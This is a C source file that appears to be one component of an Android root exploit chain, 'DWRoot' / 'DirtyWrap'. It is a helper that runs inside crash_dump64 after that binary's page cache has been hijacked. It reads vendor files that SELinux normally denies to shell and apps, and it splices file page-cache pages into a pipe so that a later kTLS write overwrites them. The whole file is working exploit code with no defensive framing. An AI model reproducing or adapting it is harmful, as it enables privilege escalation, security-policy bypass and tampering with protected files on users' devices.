// DWRoot: splicehelper with configurable length (extended from DFRoot's 16-byte version)
// Runs with crash_dump64's page cache patched to contain this code (crash_dump domain),
// which can read vendor_file-labeled files that shell/untrusted_app cannot.
//
// argv[1] = file offset (decimal)
// argv[2] = file path
// argv[3] = optional "r"  — read mode: write LEN bytes of file content to fd 0 (OUT_FD)
//           if absent     — splice mode: splice LEN bytes of file pages into fd 1 (PIPE_FD)
// argv[4] = optional length (decimal), default 16
//
// NOTE for splice mode: splice(file -> pipe) moves the file's page-cache pages into
// the pipe without copying. The caller then splices pipe -> kTLS socket so the
// DirtyWrap cursor-wrap write lands on the file's pages.
#include <syscall.h>
#include <stdlib.h>
#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>

#define OUT_FD  0
#define PIPE_FD 1

#define SKROOT_COMM "skroot_cv145930"

#ifndef PR_SET_NAME
#define PR_SET_NAME 15
#endif
#ifndef __NR_prctl
#define __NR_prctl 167
#endif

#ifndef SPLICE_F_MOVE
#define SPLICE_F_MOVE 1
#endif

/* off64_t already defined in sys/types.h */

extern long mysyscall1(unsigned long arg0, unsigned long nr);
extern long mysyscall3(unsigned long a0, unsigned long a1, unsigned long a2,
                       unsigned long nr);
extern long mysyscall6(unsigned long a0, unsigned long a1, unsigned long a2,
                       unsigned long a3, unsigned long a4, unsigned long a5,
                       unsigned long nr);

static unsigned long parse_int(char *s) {
    unsigned long val = 0;
    while (*s) { val = val * 10 + (unsigned long)(*s - '0'); s++; }
    return val;
}

static int streq(const char *a, const char *b) {
    while (*a && *b && *a == *b) { a++; b++; }
    return *a == *b;
}

void start_c(void *argblock) {
    int argc = (int)*(long *)argblock;
    char **argv = (char **)argblock + 1;

    /* Rename the bridge process (execve resets comm to the binary name) */
    static const char comm[] = SKROOT_COMM;
    mysyscall6((unsigned long)PR_SET_NAME, (unsigned long)comm,
               0, 0, 0, 0, __NR_prctl);

    if (argc < 3 || argc > 5)
        mysyscall1(1, __NR_exit_group);

    off64_t off = (off64_t)parse_int(argv[1]);
    char *target = argv[2];
    char *mode = (argc >= 4) ? argv[3] : (char *)0;
    unsigned long len = (argc >= 5) ? parse_int(argv[4]) : 16;
    if (len == 0 || len > 4096)
        mysyscall1(1, __NR_exit_group);

    int file_fd = (int)mysyscall3(
        (unsigned long)AT_FDCWD,
        (unsigned long)target,
        (unsigned long)O_RDONLY,
        __NR_openat);
    if (file_fd < 0)
        mysyscall1(1, __NR_exit_group);

    if (mode && streq(mode, "r")) {
        /* Read mode: lseek to offset, read LEN bytes, write to OUT_FD */
        /* Exit codes: 0=ok, 1=read<LEN, 2=write<LEN, 3=OUT_FD not a pipe */
        mysyscall3((unsigned long)file_fd, (unsigned long)off, SEEK_SET, __NR_lseek);
        unsigned char buf[4096];
        long n = mysyscall3((unsigned long)file_fd, (unsigned long)buf, len, __NR_read);
        if (n != (long)len)
            mysyscall1(1, __NR_exit_group);
        if (mysyscall3(OUT_FD, 0, SEEK_CUR, __NR_lseek) != (long)-29L) /* ESPIPE: fd is a pipe */
            mysyscall1(3, __NR_exit_group);
        long w = mysyscall3(OUT_FD, (unsigned long)buf, len, __NR_write);
        mysyscall1((unsigned long)(w == (long)len ? 0 : 2), __NR_exit_group);
    }

    /* Splice mode: splice LEN bytes of file pages into PIPE_FD */
    long ret = mysyscall6(
        (unsigned long)file_fd,
        (unsigned long)&off,
        PIPE_FD,
        (unsigned long)NULL,
        len,
        SPLICE_F_MOVE,
        __NR_splice);
    mysyscall1((unsigned long)(ret == (long)len ? 0 : 1), __NR_exit_group);
}
